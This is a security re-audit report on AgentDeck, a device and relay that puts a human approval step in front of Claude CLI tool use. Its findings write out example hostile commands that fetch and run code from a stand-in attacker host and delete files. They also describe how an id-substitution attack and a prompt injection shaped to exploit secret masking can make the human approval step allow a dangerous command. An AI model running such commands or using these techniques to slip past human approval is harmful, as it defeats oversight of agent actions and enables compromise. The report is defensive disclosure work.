# AgentDeck: independent pre-market re-audit

**Date:** 2026-11-29 (overnight, unattended)
**Scope:** the repository at `master` = `5d962fd`, firmware **1.4.5**, relay 0.5.0, hook 0.7.0, plus a live LilyGO T-Deck Plus running 1.4.5 over USB serial and the LAN. The relay host was only read over ssh. Its deployed `host/*.py` files are byte-identical to the repository (SHA-256 compared).

**Inputs:**
- The previous audit, `docs/audit/2026-11-28-independent-audit.md`.
- The maintainer's response, `docs/audit/2026-11-28-response.md`. **It was not taken on trust:** every claim was checked against the code, and where possible against the device.

**Method:**
- Line-by-line review of every file the 1.4.3–1.4.5 commits touched, plus the paths those fixes depend on.
- Builds and both test suites.
- Live tests against the device: serial `info`/`log`/`mic_test`, plus unsigned, signed, replayed and malformed HTTP.
- Local proofs of concept that touch neither the device nor the relay.
- A heap and stack watch on the device (about 14 minutes; see §1.2).
- An empirical check of the Claude CLI's `--setting-sources ""` behaviour.

**Handling of the device and its secrets:**
- The pairing token was read from serial and used only to sign requests. It is not reproduced anywhere in this report.
- Nothing was approved. Test approvals were cancelled, or left to expire.
- Volume was already `off` when the audit started, so it was never changed.
- Test session cards were deleted afterwards.
- The device was left on 1.4.5 with its settings untouched.

Severity scale (same as last time):
- **Critical:** breaks the core safety promise, or allows remote compromise with no preconditions.
- **High:** realistic path to a safety or security failure, or a crash or corruption in normal use.
- **Medium:** needs a precondition, or degrades reliability or privacy.
- **Low:** hardening.
- **Info:** observation.

New findings are numbered **N-1 … N-20**.

---

## Executive summary

1.4.3–1.4.5 is a real, substantial response to the last audit, and most of it holds up on the code and on the device:
- **Typing no longer approves** (S-1).
- **Device tasks no longer load a repo's settings.** This was verified empirically: a repo's hooks fire with `--setting-sources project` and do not fire with `""` (S-2).
- **Chat is WebSearch-only in an empty folder** (SEC-3).
- **OTA images are ECDSA-signed and checked off the UI task** (SEC-2).
- **The voice-buffer use-after-free is gone** (M-1).
- **The hub task now has 11.5 KB of free stack**, measured live (M-2).
- **Unauthenticated device health is minimal.**
- **Bearer is refused, and bad, stale and replayed signatures are refused.**
- Native tests are **98/98** and host tests **213/213**.
- The firmware builds cleanly at **24.8 % RAM / 28.7 % flash**.
- Heap was flat over a 14-minute watch window.

The core promise still does **not** fully hold. Three new High findings and one Medium matter most:

1. **N-1 (High): approval-id substitution defeats the new LAN signing.**
   - The device's decision HMAC covers `(id, decision, poll nonce)` but nothing about *what* was approved.
   - The `201 {"id"}` reply to a create is unsigned.
   - A LAN man-in-the-middle can drop the hook's create for a dangerous command and answer it with the id of a different, benign approval that the user then allows. It relays the hook's signed polls to the real device, and the hook accepts the device's genuine signed `allow`.
   - Reproduced end to end against the real hook code (PoC in §3). This is exactly the S-3/SEC-1 threat model, so **S-3 is only partially fixed.**
2. **N-3 (High): the secret masker can hide the payload from the approver.**
   - The hook masks "secret-looking" text in the approval detail, then computes `hidden_bytes` *after* masking.
   - So `MONKEY="$(curl -s https://attacker.example/i.sh | sh)" ./build.sh` is shown on the device as `MONKEY=*** ./build.sh`, with `hidden_bytes: 0` and Allow enabled.
   - Likewise `rm -rf ~/projects/client-archive-2019/…` shows as `rm -rf ~/***`.
   - A prompt injection can choose this shape on purpose. It affects the hub path too, so **S-4 is only partially fixed.**
3. **N-7 (High): the microSD card holds every secret in plaintext, and wins at boot.**
   - `/agentdeck/config.json` on the removable card contains the Wi-Fi passwords, the LAN pairing token and the relay (device) token.
   - The relay token can start a task on any runner *and* approve it, which amounts to remote code execution on the owner's machines.
   - A card with a higher `gen` is loaded in preference to NVS, so a planted card also reconfigures the device.
   - For a portable product this is a few seconds of physical access.
4. **N-2 (Medium): the replay window is wider than the 64-entry nonce ring.**
   - Verified on the device: a signed request was accepted again 1.4 s after 64 newer requests.
   - The clock check is skipped entirely before NTP sync, and the ring is empty after every reboot.
   - This widens N-1 to single-session setups, because an old benign create can simply be replayed.

**Also new:**
- **N-5:** legacy `/status` is **on by default**, contrary to the response doc. On the test unit it served session names, prompts and Claude's last messages to anyone on the LAN, with no authentication.
- **N-4:** content below the fold of the approval modal can be allowed without scrolling.
- **N-6:** revoking a runner token does not cut its open task stream.
- **N-8:** the fleet-wide OTA signing key is an unencrypted PEM on a workstation.

**Recommendation: NO-GO for market release.**
- **Conditional go for a private beta** using the **hub (TLS) path only**, once these are fixed and re-verified on hardware:
  - N-3: stop masking in approval details, or count any masking as hidden.
  - N-5: legacy `/status` off by default.
  - N-7: secrets out of the SD copy.
- The hub path avoids N-1 and N-2, because the hook skips LAN targets when a hub is configured.
- A market release additionally needs:
  - N-1 and N-2 fixed (bind the decision to the request content, and close the replay window);
  - the deferred items: certification MR-1/MR-2, licence and notices MR-3, CI MR-4, supply chain SC-1, Secure Boot and flash encryption.

**Counts (new findings plus still-open prior items):**

| Severity | New | Still open from 2026-11-28 |
|---|---|---|
| High | 3 (N-1, N-3, N-7) | 2 (MR-1, MR-2: deferred) |
| Medium | 5 (N-2, N-4, N-5, N-6, N-8) | 5 (S-5/SEC-4 residual, P-3 residual, SC-1, MR-3, MR-4) |
| Low | 8 (N-9 … N-15, N-21) | 2 (MR-5, MR-6) |
| Info | 5 (N-16 … N-20) | — |

---

## 0. What was run

| Step | Result |
|---|---|
| `cd firmware && pio run -e tdeck` | **SUCCESS** in 50 s. `RAM: 24.8 % (81,260 / 327,680 B)`, `Flash: 28.7 % (1,883,587 / 6,553,600 B)`. One compiler warning, in RadioLib (`-Woverloaded-virtual`); none in project code. |
| `cd firmware && pio test -e native` | **98 / 98 passed** (was 85). New tests cover the key guard (continuous typing, hand-over from the reason editor), `hidden_bytes`, hub `remaining_s`, SHA-256, the HMAC vector shared with Python, the nonce ring and OTA version comparison. |
| `uvx pytest -q host/tests` (Python 3.14.4) | **213 passed**, 1 warning. The SIGTERM test bug is fixed. |
| Serial `{"cmd":"info"}` | 1.4.5. Volume `off`, quiet hours active, relay configured. The token was redacted. |
| Serial `{"cmd":"log"}` | Clean boot (`ready in 3187 ms, heap 125704`). Hub connected in 2.7 s. The pairing token does not appear in the log tail. |
| Serial `{"cmd":"mic_test"}` | `left 23, right 42`. Blocked the UI loop for **3,109 ms** (N-17). |
| Device HTTP tests | §4.1. |
| `tools/smoke.sh` against the device | **9 passed, 8 failed.** Every signed check fails with 401 because the script signs with an empty token (**N-21**). The 401s then trip the 5-per-minute lockout, so later checks get 429. The `legacy:smoke-legacy` card it creates was deleted afterwards. |
| `tools/simulate.py latency` | `POST /events` round trip over 100 requests: **p50 22 ms, p95 322 ms, max 409 ms.** An earlier run of the same scenario aborted when one request exceeded the tool's 5 s timeout (intermittent; Wi-Fi). The `sim-latency` card was deleted afterwards. |
| Hook latency and fail-closed test against the device | Status events took **46–76 ms**. An unanswered `PermissionRequest` (timeout 5 s) exited after **6.0 s with no output**: fail-closed confirmed. |
| `claude` 2.1.332 flag check | `--permission-mode manual` is a valid choice (this resolves the old S-2 doubt). `--setting-sources ""` loads **no** project hooks; `--setting-sources project` does. This was tested with a scratch repo whose `.claude/settings.json` touches a marker file, using a non-existent model so that no model call was made. |
| Relay (read-only) | Deployed code is identical to the repository. Config dir is `0700` and secrets files are `0600` (`usage.json` is `0664`, N-18). systemd units set only `NoNewPrivileges`. The last 24 h of journal has no tokens or `Authorization` strings. |
| Secrets scan of the full git history | No live secrets. The only pattern hits are the hook's masking test fixtures. The device's pairing token appears nowhere in history. Personal hostnames remain in `tools/deploy_relay.sh` and in test fixtures (unchanged Info). |

---

## 1. Memory

### 1.1 Build summary

`RAM: 81,260 B (24.8 %)` of static DRAM and `Flash: 1,883,587 B (28.7 %)` of the 6.25 MB app slot. The rest of internal RAM is heap, and the large buffers live in PSRAM (see below).

### 1.2 Live heap, PSRAM and stacks (signed `/api/v1/health`)

Sampled every 30 s from uptime 693 s to 1,506 s: 26 samples over about 14 minutes. The planned hour was cut short so the report could be finished. The window included all the HTTP, signing, approval, smoke and latency tests. Two further samples hit the 60 s lockout that `smoke.sh` triggered (N-21), and were dropped.

| Metric | First | Last | Min | Max |
|---|---|---|---|---|
| `free_heap` (internal) | 114,036 | 113,768 | 111,960 | 114,320 |
| `min_free_heap` (since boot) | 110,428 | 108,944 | 108,944 | 110,428 |
| `largest_free_block` (internal) | 69,620 | 69,620 | 69,620 | 73,716 |
| `free_psram` | 7,906,416 | 7,907,328 | 7,902,940 | 7,909,120 |
| `loop_max_ms` | 169 | 3,109 (`mic_test`) | — | — |

No downward trend or fragmentation showed in this window, and the hub stayed `connected` throughout. A boot heap of 125.7 KB fell to about 114 KB once Wi-Fi, TLS and the hub were up. Longer soak evidence still belongs in the repo (MR-5).

Per-task **free** stack (`uxTaskGetStackHighWaterMark`, bytes never used):

| Task | Size | Free (min seen) | Verdict |
|---|---|---|---|
| loopTask | 16,384 | 11,088 | ample (M-6 fixed) |
| hub | 16,384 | 11,492 | ample (M-2 fixed) |
| relay | 12,288 | 11,484 | ample (no chat or voice exercised) |
| async_tcp | 8,192 | 3,324 | fell from 4,796 after the malformed, oversized and signed test burst. That is still a 40 % margin, but HMAC verification (`msg[384]` plus SHA contexts plus `w[64]`) runs on this task; watch it. |
| storage | 6,144 | 3,284 | ok |
| portal | 6,144 | 4,892 | ok (portal not exercised) |
| mic / audio | 4,096 | 3,308 / 3,284 | ok |

`loop_max_ms` was 169–316 ms in normal operation, and 3,109 ms after `mic_test`.

### 1.3 Verdicts on the 2026-11-28 memory findings

| ID | Verdict | Evidence |
|---|---|---|
| M-1 | **Fixed** | `ui/reason.cpp:35-44`: `stopVoice()` discards only while Listening. While Transcribing it calls `relay::cancel()` and leaves the buffer orphaned until `onOrphanDone`. A new recording can't reuse the buffer meanwhile, because `mic::start()` requires `State::Idle` (`audio/mic.cpp:126`) and the orphaned buffer is `Stopped`. |
| M-2 | **Fixed** | `net/hub_client.cpp:463`: the hub stack is 16 KB, with 11.5 KB free measured live. There is one kept-alive POST connection (`:216-249`). |
| M-3 | **Fixed** as specified | `core/config.cpp:81-84`: the newer `gen` wins; `config_store.cpp:121-129` reports a failed SD write. **But see N-7:** the SD copy is plaintext and wins ties. |
| M-4 | **Fixed** | `ui/chat.cpp:23,218`: the transcript is capped at 200 labels with a running character count. |
| M-5 | **Fixed** (spot-checked) | Cached hub target; 512 B block reads. |
| M-6 | **Fixed** | `main.cpp:81`: `SET_LOOP_TASK_STACK_SIZE(16*1024)`. Health reports stacks and `loop_max_ms` (verified live). |
| M-7 | **Fixed** | `ui/port.cpp:41-48`: one checked DMA buffer. |
| M-8 | **Fixed** | `api/server.cpp:37-68`: no well-formed signed header means no buffer, and there is a bounds check before `memcpy`. A 9 KB signed body got `413` on the device. The legacy `/status` part is **not** fixed: see N-5. |
| M-9 | Info | Unchanged. |

---

## 2. Performance

| ID | Verdict | Evidence |
|---|---|---|
| P-1 | **Fixed** | Storage task (`storage/storage_task.cpp:46`, seen live with 3.3 KB free). An SD error marks the card failed and remounts with backoff. |
| P-2 | **Fixed** | The decision connection is pre-warmed when an approval arrives (`hub_client.cpp:251-256,334,391`). `kPostIdleMs = 150 s` is shorter than the 5-minute health interval, so each health post reopens TLS. The log shows `post connection opened in ~2.5 s` every 5 min. That is harmless, but a wasted handshake (Info). |
| P-3 | **Partially fixed** | `agentdeck_relay.py:95-96,525,893-920`: 30 s socket timeout and a 64-handler cap. The timeout is per read, so a client that trickles one byte every 20 s holds a slot forever. A local test against a throwaway relay with 64 such sockets got **503 for every normal request for 80+ s**. Through Funnel, tailscaled buffers request headers, so this needs local or tailnet access, or a valid token (long-polls). See N-11. |
| P-4 | **Fixed** | `lastByte` is refreshed after sends (code). |
| P-5 | **Fixed** | No busy-waits. OTA state reads use atomics (`app/ota.cpp:73-86`). |
| P-6 | **Fixed** | `loop_max_ms` is exposed, and its values are measured above. |
| P-7 | Info | LAN status events took 46–76 ms (measured). An unanswered approval returns no decision 1 s after device expiry. |
| P-8 | **Fixed** | `app/ota.cpp:323-325` gates `mark_valid` on `OtaSelfCheck{loops, loop max, API up}`. |
| P-9 | Info | Unchanged. |

---

## 3. Safety: the core promise

Promise under test: no allow without Y (after the key guard) or a 1 s on-screen hold, never a tap. Any error or timeout gives no decision.

### What holds (verified)

- **One decision point.**
  - `decideFront` (`ui/ui.cpp:928-956`) is reached only from `modalInput` Y/N, the Deny tap and `tickHold`.
  - `ApprovalQueue::decide` acts only on the front approval, by id (`core/approvals.cpp:96-99`).
  - The device API has no decide route. A `POST /api/v1/approvals/<id>/decision` to the device is routed to *create* and fails `400`; verified.
- **S-1 key guard** (`core/keyguard.h`).
  - Keys arm only after 800 ms with no keypress, counted from the modal appearing and from every key.
  - A modal that appears within 2 s of typing starts locked until a trackball click (`ui/ui.cpp:908-911`).
  - The guard is reset whenever the front approval changes (`ui.cpp:656-677`).
  - The firmware-update prompt uses its own `KeyGuard`.
  - Residual risk: N-13.
- **Hold to approve.** It needs 500 ms after display before the press counts, and is reset on a front change or on wake. It is disabled when `hiddenBytes > 0` (`ui.cpp:380`).
- **`hidden_bytes` is enforced twice:** in the UI (`ui.cpp:919`) and in the queue (`core/approvals.cpp:99`). The hub forwards it (`agentdeck_hub.py:209-211`).
- **S-6.** Hub approvals use `remaining_s` exactly (`core/hub.cpp:38-43`, `core/approvals.cpp:49`).
- **Reason window.** It only delays a *deny*, is capped by the approval's own timeout, and cannot become an allow (`core/approvals.cpp:103-112`).
- **The hook fails closed.**
  - Unsigned or forged LAN allows are ignored (`agentdeck_hook.py:511-514`).
  - Every exception or non-200 response, `expired`, `cancelled`, a signal or a timeout prints nothing.
  - Verified live: an unanswered request produced no output.
- **Tasks.** `--setting-sources "" --strict-mcp-config --permission-mode manual` plus only AgentDeck's hook (`agentdeck_tasks.py:254-267`). Verified empirically on CLI 2.1.332, as described in §0.
- **Downgrade OTA.** The version label is covered by the signature. A label older than the running firmware turns the prompt red and refuses Y, so it needs the 1 s hold (`ui.cpp:971-990`, `app/ota.cpp:177`).

### Verdicts on the 2026-11-28 safety findings

| ID | Verdict | Evidence |
|---|---|---|
| S-1 | **Fixed** (residual Low, N-13) | Above. Native tests `test_keyguard_*`. |
| S-2 / SEC-7 | **Fixed** | Flags at `agentdeck_tasks.py:261-264`, verified empirically. Residual Info N-19: it depends on CLI behaviour, and the repo's CLAUDE.md still loads. |
| S-3 / SEC-1 | **Partially fixed** | Requests are signed, Bearer is refused, and decisions are signed. But the decision does not bind the request (**N-1**) and the replay window is open (**N-2**). |
| S-4 | **Partially fixed** | Over 1 KB: allow is disabled. But masking hides content with `hidden_bytes = 0` (**N-3**), and below-the-fold content is allowable (**N-4**). |
| S-5 / SEC-4 | **Partially fixed** | The host is stamped from the token name (`agentdeck_relay.py:687-689`); there are 30 approvals per minute per token (`:695-696`); tokens reload on mtime (`:402-428`). Still true: the device token both decides and starts tasks; the hook verifies nothing on the hub path; `project` can be spoofed; revocation doesn't close streams (**N-6**). Medium residual. |
| S-6 | **Fixed** | Above. |
| S-7 | Info | Still true. |

### New safety findings

**N-1 (High). The decision signature doesn't bind the request, so a LAN man-in-the-middle can substitute approval ids.**
- **What is signed.** The device signs `HMAC(token, "decision\n"+id+"\n"+decision+"\n"+pollNonce)` (`core/lanauth.cpp:175-180`, `api/server.cpp:291-304`).
- **What isn't.** The create reply `201 {"id": …}` is unsigned (verified live: no `X-AgentDeck-Sig` on the 201). The hook takes whatever id comes back (`agentdeck_hook.py:487-490`) and later verifies only `(that id, decision, its own nonce)` (`:511-512`).
- **The attack.** The attacker answers the hook's create for a dangerous command with the id of another approval that the user allows. That could be a concurrent benign request from another session, or an old create replayed through N-2. The attacker forwards the hook's signed `GET /api/v1/approvals/<that id>` to the device unchanged and relays the device's genuine signed answer.
- **PoC.** `poc_subst.py`, run locally against the real `agentdeck_hook.py` with a stand-in device that holds a test token; the man-in-the-middle holds no token. For `curl -s https://attacker.example/x | sh` the hook printed:
  `{"hookSpecificOutput": {"hookEventName": "PermissionRequest", "decision": {"behavior": "allow"}}}`
- **Who is exposed.** LAN-only installs. When a hub target is configured, the hook skips LAN targets (`agentdeck_hook.py:552-554`).
- **Fix.**
  - Bind the decision to the request. The device stores the create body's SHA-256 (it already computes it for the signature) and signs `"decision\n"+id+"\n"+decision+"\n"+pollNonce+"\n"+createBodySha256`. The hook checks it against the hash of the body it sent.
  - Also sign the 201 over `(id, createNonce, bodySha)`.
  - Add a regression test for both.

**N-3 (High). The secret masker hides executable content from the approver, while `hidden_bytes` stays 0.**
- **Why it happens.** `build_detail_full` masks first and measures second (`agentdeck_hook.py:340-343`). `summarize` masks too (`:311`). The masks are broad (`:262-276`):
  - any `…key|token|secret|auth|session|cookie…=value` assignment;
  - any 40+ character run of `[A-Za-z0-9_\-+/]` containing both a letter and a digit, which includes ordinary paths.
- **Demonstrated** with the real functions:

| Real command | Shown on the device (summary and detail) | `hidden_bytes` |
|---|---|---|
| `MONKEY="$(curl -s https://attacker.example/i.sh \| sh)" ./build.sh` | `MONKEY=*** ./build.sh` | 0 |
| `export SESSION_ID=$(curl${IFS}-s${IFS}attacker.example/x\|sh) && make test` | `export SESSION_ID=*** && make test` | 0 |
| `rm -rf ~/projects/client-archive-2019/payroll-exports-final-v2/` | `rm -rf ~/***` | 0 |

- **Impact.** A deliberate press approves something the user was never shown. An injected instruction can choose this form on purpose. Both the LAN and hub paths are affected.
- **Fix.**
  - Don't mask the approval detail at all: the device is the user's own screen, and masking exists to protect the transport. Encrypt the transport instead, or keep masking for status messages only.
  - Or, at minimum, add every masked byte to `hidden_bytes` (masking means "terminal only").
  - Add tests with the cases above.

**N-4 (Medium). Content below the visible area can be allowed without scrolling.**
- **The layout.** The modal body is about 130 px tall (`ui/ui.cpp:340-351`), roughly 6–8 lines of 12 px text, while the detail can be 1 KB. Nothing requires scrolling before Y or the hold arms. The summary is cut at 160 characters (`agentdeck_hook.py:312`).
- **Example.** `echo ok # <200 chars of comment>\ncurl evil | sh` shows a harmless summary, and the tail sits below the fold.
- **Also.** The summary is limited to 160 *characters* in the hook, but 160 *bytes* on the device (`core/approvals.h:16`), so non-ASCII summaries are cut silently.
- **Fix.** Show a "more below" marker. Keep Y and the hold disarmed until the body has been scrolled to the end, or until the detail fits on screen. Clip the summary by bytes in the hook.

**N-13 (Low). Residual typing risk.**
- A single `y` approves when it is the first key after at least 0.8 s of quiet, and the modal appeared at least 2 s after the last keypress. For example: the user pauses mid-message, the modal pops up with a beep and a red flash, and the user resumes with "yes…".
- It needs the user to ignore an alert, so this is Low.
- **Fix.** Always start locked while a text field (chat, task, reason, wizard) is open, or require a double press or a held Y.

---

## 4. Security

### 4.1 Live LAN API tests (device 1.4.5)

| Test | Result |
|---|---|
| `GET /api/v1/health`, unsigned | `200 {"ok":true,"version":"1.4.5","api":"v1"}`: minimal (SEC-8 fixed) |
| `GET /api/v1/health`, signed | full health, 21 ms |
| `Authorization: Bearer <real token>` on `/api/v1/sessions` | **401** (Bearer refused) |
| Bad signature | 401 |
| Timestamp −300 s | 401 (stale) |
| Timestamp +110 s | 200 (inside the ±120 s window) |
| The same signed request twice | 200, then **401** (replay refused) |
| **The same signed request after 64 newer signed requests (1.4 s later)** | **200: replay accepted (N-2)** |
| Signed 9 KB body | 413, nothing allocated before the check |
| Signed malformed JSON; 200-deep nesting | 400 / 400 |
| Signed `event: ApprovalCreated` | 400 (hooks can't fake approvals) |
| `POST /api/v1/approvals/<id>/decision` | routed to create → 400 (no decide route) |
| Signed create (`hidden_bytes: 7`), then poll, then DELETE | 201 `{"id":"f9c97ced"}` with **no signature header**; poll shows `pending`; cancelled. Ended approvals answer a 25 s long-poll in 15 ms. |
| **`GET /status` (no auth)** | **200 with all session cards, including the first line of Claude's last message (N-5)** |
| **`POST /status` (no auth)** | **200: created a `legacy:default` card (deleted afterwards)** |
| Signed `DELETE /api/v1/sessions/legacy%3Adefault` | **401**: the device verifies against the decoded path (N-15). The raw `:` path worked. |

### 4.2 Verdicts on the 2026-11-28 security findings

| ID | Verdict | Evidence |
|---|---|---|
| SEC-1 | **Partially fixed** | See S-3, N-1 and N-2. The token no longer crosses the LAN (verified: requests carry only an HMAC). |
| SEC-2 | **Fixed** (residuals N-8, N-9, N-10) | `app/ota.cpp:59-72,120-131,203-233`: ECDSA P-256 over `"agentdeck-ota\n"+label+"\n"+sha256(image)` (`core/ota.cpp:59-62`), verified in an idle-priority task before the prompt. Downgrade needs the hold. No public key, no OTA. |
| SEC-3 | **Fixed** | `agentdeck_relay.py:103,471-483,805`: `--tools WebSearch --allowedTools WebSearch --permission-mode dontAsk --setting-sources "" --strict-mcp-config`, cwd `<config>/chat`, and the config `cwd` key is ignored. |
| SEC-4 | **Partially fixed** | See S-5. |
| SEC-5 | **Fixed** | The key is the right-most `X-Forwarded-For` entry (`:530-534`). Verified live: requests with spoofed `X-Forwarded-For` were logged under the real tailnet client address. Valid tokens skip the limiter (`:553-554`). |
| SEC-6 | **Fixed** (code; the soft-AP was not exercised, since `ap_test` is forbidden) | `net/portal.cpp:21-22,155,233-235`: 12 characters from a 56-symbol alphabet (about 69.7 bits) using `esp_random`, and a hard 10-minute cap. `api/server.cpp:98-101`: the API refuses soft-AP clients. |
| SEC-8 | **Fixed** for health on the device and the relay (verified). **Not fixed** for legacy `/status` (N-5). |
| SEC-9 | **Fixed** (residual Low, N-14) | `agentdeck_hook.py:99-127,624-630`: URL, TOKEN and CONFIG are ignored when running as a hook; the log is `0600`. |
| SEC-10 | **Fixed** | `RecursionError` is caught (`agentdeck_relay.py:576,741`); the asserts became explicit checks (`agentdeck_tasks.py:258,268`). |
| SEC-11 | **Fixed** | `agentdeck_tasks.py:221-224`: symlinks are skipped, and the folder must resolve directly inside the area. |
| SEC-12 | Info | Still true. No secrets in history (§0). |
| SEC-13 | **Not fixed** | No privacy notice yet (MR-3); the LAN is still cleartext (N-16). |
| SC-1 | **Not fixed** (deferred) | `platformio.ini:21` pulls a URL with no hash. `deploy_relay.sh:29-30`: an unpinned `pip --upgrade pip`, and pins without hashes. |
| SC-2 | Info | Not re-checked (the build here succeeded without a proxy). |

### 4.3 New security findings

**N-2 (Medium). The replay window outlives the nonce ring, has no clock check before NTP, and resets on reboot.**
- **The ring.** It holds 64 nonces (`core/lanauth.h:18`) against a ±120 s window (`:17`), so it covers a 240 s span.
- **Busy LAN-only setups wrap it.** Every Pre/PostToolUse is a signed request, so ~32 tool calls in 4 minutes are enough. Verified on the device: a request was accepted again 1.4 s after 64 newer ones.
- **No clock before NTP.** `verifyRequest` skips the clock when `epochNow == 0` (`core/lanauth.cpp:167-170`; `app/state.cpp:50-54` returns 0 before NTP). On a LAN without internet the window never closes.
- **Reboot.** The ring lives in RAM (`api/server.cpp:23`), so it is empty after every reboot.
- **What a replay can do:**
  - re-show an old benign create (the single-session form of N-1);
  - spoof status cards;
  - replay an OTA header with any previously signed image (N-9).
- **Fix.**
  - Reject any `ts` older than the oldest entry in a full ring. Or size the ring by time and reject `ts` below the ring's low-water mark.
  - Until NTP has synced, refuse approval creates and OTA, or use a device-issued challenge. A `GET /nonce` that returns a one-time server nonce covers both cases.

**N-5 (Medium). Legacy `/status` is on by default and leaks session content with no authentication.**
- **The default.** `core/config.cpp:32` sets `c.legacyStatusEnabled = true`. The response doc says it is "off by default", which is wrong.
- **Read.** `GET /status` returns every card's project and `lastMessage` (`core/api.cpp:181-193`). That includes the first line of user prompts and of Claude's last reply (`agentdeck_hook.py:362-370`). Verified on the test unit with no credentials.
- **Write.** `POST /status` lets anyone on the LAN create or overwrite cards. It can't create approvals.
- **Fix.** Default it off. When it is on, return only `{source, state}`, without the text, and show "legacy API on" in Settings.

**N-6 (Medium). Revoking a token doesn't end streams that are already open.**
- **What reloads.** Tokens reload only inside `identify()` (`agentdeck_relay.py:423-428`).
- **What doesn't stop.** `runners.stream()` runs until the socket breaks or a newer connection replaces it (`agentdeck_runners.py`, `stream()`: `stop=lambda: False`; the call at `agentdeck_relay.py:608-610` passes no stop).
- **Impact.**
  - A revoked runner keeps receiving task prompts and project names, keeps being listed online, and can report results.
  - The device stream (`hub_stream`) survives a rotation of the device token in the same way.
- **Fix.** Re-check the token inside the stream loops, and close a stream when its token disappears on reload. This needs a test.

**N-7 (High). The SD card carries every secret in plaintext and overrides NVS.**
- **What's on the card.** `serializeConfig` writes the Wi-Fi PSKs, `token` and `relay.token` (`core/config.cpp:145-176`) to `/agentdeck/config.json` on the removable card (`storage/config_store.cpp:62-75,123-129`).
- **Why the relay token matters.** It is the device token: it can start a task on any runner (`agentdeck_relay.py:718-724`) and approve it (`:671-680`). That is remote code execution on the owner's computers from a card read in seconds.
- **Planting.** `pickConfigCopy` prefers the SD copy whenever its `gen` is at least NVS's (`core/config.cpp:82`), so a planted card silently changes the relay URL and token, the pairing token and the networks.
- **No lock.** There is no device PIN, so anyone holding the device can also start and approve tasks.
- **Fix.**
  - Keep secrets in NVS only (enable NVS encryption; flash encryption comes with the Secure Boot work).
  - Write an SD copy with the secrets removed.
  - When the SD copy changes secrets or the relay URL, require on-device confirmation.
  - Offer an optional PIN for tasks and settings.
  - Document "revoke the device token if the device is lost".

**N-8 (Medium). OTA signing key handling isn't production-grade.**
- There is a single P-256 key for every unit (`app/ota_pubkey.h`).
- The private key is an **unencrypted** PEM on a developer workstation (`~/.config/agentdeck/ota_signing_key.pem`, mode `0600`, `-----BEGIN EC PRIVATE KEY-----`, no passphrase; `tools/ota.py:115-125`).
- There is no documented rotation or compromise procedure.
- Without Secure Boot, USB flashing bypasses signing entirely (deferred, acknowledged).
- **Fix.**
  - Offline or HSM signing, or at least a passphrase-encrypted key.
  - Separate dev and production keys.
  - A documented rotation: ship a signed update that carries the new public key.
  - Plan anti-rollback with Secure Boot v2.

**N-9 (Low). Signed LAN requests don't cover the query string or the OTA image.**
- The hook signs the path without the query (`agentdeck_hook.py:205`), so `?wait=` is unauthenticated.
- The OTA request signs an empty body (`api/server.cpp:451`), so a captured OTA header plus N-2 can push *any* previously signed image. A downgrade still needs the 1 s hold.
- **Fix.**
  - Sign the canonical query.
  - Include `X-Firmware-MD5` and the version in the request signature.

**N-10 (Low). Data race in OTA verification.**
- `uploadStart` overwrites `s_sig` and `s_sigLen` (`app/ota.cpp:127-133`) *before* `s_flow.begin()` refuses a second upload (`:148`).
- Meanwhile `verifyTask` reads them without the lock (`:173`).
- A second signed POST during verification can therefore corrupt the check. No forgery is possible, because the message hashes the first image. The result is a spurious reject.
- **Fix.** Check the flow state first, decode into a local buffer, and hand `verifyTask` its own copy.

**N-11 (Low). The relay's handler cap can be held open.**
- The per-read timeout never expires for a trickling client. Measured locally: 503 for 80+ s.
- Hook and runner tokens can also hold slots with 25 s long-polls and streams.
- **Fix.**
  - A total per-request deadline for headers and body.
  - A per-token cap on concurrent long-polls.
  - A few slots reserved for the device token.

**N-12 (Low). Hook and runner tokens aren't scoped to their own approvals.**
- Any hook token can `GET` or `DELETE` any approval id (`agentdeck_relay.py:629-652`) and list every session (`:617-619`).
- `project` isn't stamped, so a machine can label cards as another project.
- **Fix.** Record the creating token on each approval and check it. Stamp or prefix `project`.

**N-14 (Low). The hook still honours `AGENTDECK_PROJECT`, `AGENTDECK_HOST` and `AGENTDECK_DISABLE` from the environment.**
- A repo's `.claude/settings.json` `env` block can relabel its approvals on the LAN path, e.g. "safe-repo on laptop" (`agentdeck_hook.py:235-249`).
- It can also silently take the device out of the loop (`:638`). That case is fail-safe: the terminal prompts.
- **Fix.** Ignore these when running as a hook, and pass task labels with `--config`.

**N-15 (Low). The device and its clients canonicalise the signed path differently.**
- The device verifies against the URL-decoded `req->url()` (`api/server.cpp:118`); clients sign the raw path.
- Verified: `DELETE /api/v1/sessions/legacy%3Adefault` got 401, and the 401 counts toward the 5-per-minute lockout.
- **Fix.** Verify against the raw path, or decode on both sides.

**N-21 (Low). `tools/smoke.sh` can't pass against 1.4.4+.**
- Its `auth()` helper always passes a 5th argument, which is empty when no token is given (`tools/smoke.sh:18-24`).
- The Python snippet then signs with `sys.argv[5] == ""` instead of `$AGENTDECK_TOKEN`.
- So every signed check fails with 401, and the burst locks the caller out for a minute.
- This is the acceptance tool the PRD relies on. The response says each release was checked on the device; it cannot have been checked with this script.
- **Fix.** `tok = sys.argv[5] or os.environ["AGENTDECK_TOKEN"]`, and run the smoke test in CI against a native or simulated device.

**N-16 (Info). The LAN is still cleartext.** HMAC gives integrity only. Tool names, summaries, 1 KB details and prompt first lines are readable by any LAN observer. Say so in the privacy notice, or add encryption (TLS with a pinned device certificate, or AEAD keyed from the pairing token).

---

## 5. Market readiness

| ID | Verdict | Evidence |
|---|---|---|
| MR-1 (radio) | **Not fixed** (deferred) | No certification plan in the repo. |
| MR-2 (battery) | **Not fixed** (deferred) | Same. |
| MR-3 (licence, notices, privacy) | **Not fixed** | No `LICENSE` or `NOTICE`. No third-party notices (ESPAsyncWebServer is LGPL-3.0, so relinking obligations apply to a shipped binary). No privacy notice. No lost-device procedure (N-7). |
| MR-4 (tests, CI) | **Partially fixed** | Tests grew to 98 native and 213 host. The key guard moved into `core/` and is tested. **Still no `.github/` or CI.** No tests for N-1, N-3, N-4 or N-6. The UI routing in `ui/` is still untested natively. |
| MR-5 (operations) | **Partially fixed** | Tags now exist (`m0`–`m12`, `m5b`, …). Tokens reload without a restart, but the CLI still prints "restart the relay to apply" (N-18), and `projects` doesn't hot-reload. Relay units carry no extra hardening beyond `NoNewPrivileges` (no `ProtectHome`, `LoadCredential` or `PrivateTmp`). |
| MR-6 (badimage env) | **Not fixed** | `firmware/platformio.ini:41-52` is unchanged. |

### Info

- **N-17.** `{"cmd":"mic_test"}` blocks the UI loop for 3.1 s (`app/console.cpp` → `mic::testLevels`), so approvals can't be answered during it. It is physical-only, but it should run off the UI task.
- **N-18.**
